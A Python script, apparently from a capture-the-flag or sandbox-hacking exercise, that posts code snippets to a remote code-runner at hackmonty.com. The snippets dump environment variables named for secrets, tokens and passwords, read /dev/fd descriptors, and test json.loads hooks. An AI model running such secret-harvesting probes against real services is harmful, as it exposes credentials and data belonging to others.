import httpx, json, time
client = httpx.Client(timeout=15)

tests = [
    # Try ALL possible env var names
    ("all_env_vars", """import os
keys = ['SECRET','secret','Secret','FLAG','flag','Flag','KEY','key',
        'SECRET_KEY','secret_key','SECRET_KEY_BASE','SECRET_TOKEN',
        'API_KEY','PASSWORD','TOKEN','PASS','PWD','HOME','USER',
        'HACKMONTY','MONTY','SHELL','TERM','PATH','LANG','LC_ALL',
        'MAGIC','CIPHER','ZENITH','QUANTUM','DRIFT','HM2026',
        'TEMP','TMP','TMPDIR','DISPLAY','HOSTNAME','HOST',
        'DB_HOST','DB_NAME','DB_USER','DB_PASSWORD',
        'APP_SECRET','APP_SECRET_KEY','APP_TOKEN',
        'AUTH_TOKEN','ACCESS_TOKEN','REFRESH_TOKEN',
        'JWT_SECRET','SESSION_SECRET','COOKIE_SECRET',
        'CIPHER_ZENITH_QUANTUM_DRIFT_HM2026',
        'USER_SECRET']
found = []
for k in keys:
    v = os.getenv(k)
    if v is not None:
        found.append(f'{k}={v}')
print(f'Found: {len(found)}')
for f in found:
    print(f'  {f}')"""),

    # Try reading /dev/fd directly
    ("dev_fd", """from pathlib import Path
for i in range(10):
    try:
        p = Path(f'/dev/fd/{i}')
        data = p.read_bytes()
        print(f'fd {i}: {len(data)} bytes, hex: {data[:32].hex()}')
        try:
            print(f'  text: {data.decode(\"utf-8\", errors=\"replace\")}')
        except:
            pass
    except Exception as e:
        print(f'fd {i}: {type(e).__name__}')"""),
    
    # Try json.loads with parse_float/parse_int hooks
    ("json_hooks", """import json
try:
    r = json.loads('{"a": 1}', parse_float=lambda x: x)
    print(f'ok: {r}')
except Exception as e:
    print(f'parse_float: {type(e).__name__}: {e}')
try:
    r = json.loads('{"a": 1}', parse_int=lambda x: int(x) * 2)
    print(f'ok: {r}')
except Exception as e:
    print(f'parse_int: {type(e).__name__}: {e}')"""),
]

for label, code in tests:
    if not code.strip(): continue
    try:
        r = client.post("https://hackmonty.com/run/",
            headers={"content-type": "application/json"},
            json={"code": code}, timeout=15)
        body = r.json()
        po = body.get("print_output", "").strip()
        err = body.get("error", "")
        kind = body.get("kind", "")
        print(f"=== {label} ===")
        if po:
            for line in po.split('\n'):
                print(f"  {line}")
        if err: print(f"  ERR: {err[:300]}")
        if kind not in ("completed", "runtime_error"):
            print(f"  KIND: {kind}")
    except Exception as e:
        print(f"  ERROR: {e}")
    time.sleep(2)

client.close()
